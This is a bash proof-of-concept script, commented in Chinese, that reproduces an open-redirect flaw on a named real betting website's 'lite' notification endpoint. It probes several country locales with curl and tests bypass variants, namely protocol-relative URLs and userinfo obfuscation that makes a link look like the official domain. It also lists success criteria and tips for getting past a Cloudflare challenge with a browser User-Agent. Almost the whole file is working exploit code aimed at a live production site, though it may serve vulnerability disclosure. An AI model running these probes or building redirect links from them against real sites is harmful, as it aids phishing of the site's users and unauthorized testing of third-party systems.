#!/usr/bin/env bash
# Betika lite 前端开放重定向 —— 复现脚本
# 目标：https://www.betika.com/lite/<locale>/notifications/redirectcountrybanner?url=<target>
# 特性：零凭据；url 参数原值写入 302 Location；多国 locale 共用同一处理逻辑

HOST="${HOST:-https://www.betika.com}"
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
PAYLOAD="${PAYLOAD:-https://example.com}"

probe() {
  local locale="$1" url="$2"
  echo "===== locale=$locale  url=$url"
  curl -sS -o /dev/null -D - --max-time 20 \
    -H "User-Agent: $UA" \
    "${HOST}/lite/${locale}/notifications/redirectcountrybanner?url=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$url")&dismissable=true&preferred_locale=${locale}" \
    | grep -iE '^(HTTP/|location:|x-powered-by:|x-host:)'
  echo
}

# 1) 基准：完整外部 URL
probe en-ke "$PAYLOAD"

# 2) 多市场存在性
probe en-gh "https://example.org"
probe fr-cd "https://example.net"

# 3) 协议相对 URL（绕过 http(s) 前缀判断）
probe en-ke "//example.com"

# 4) userinfo 混淆（外观为官方域）
probe en-ke "https://www.betika.com@example.com"

# 判据：
#   HTTP/2 302 且 location 与传入值一致（协议相对时 location 亦为 //example.com）
#   同时可见 x-powered-by: PHP/7.2.34
#
# 反例排查：
#   - 403 / challenge 页 → UA 缺失或被 CF 拦，换成浏览器 UA 重试
#   - 200 页面而非 302 → 缺 dismissable=true / preferred_locale，或 locale 段不匹配
#   - 404 → 路径前缀错了，必须 /lite/<locale>/notifications/redirectcountrybanner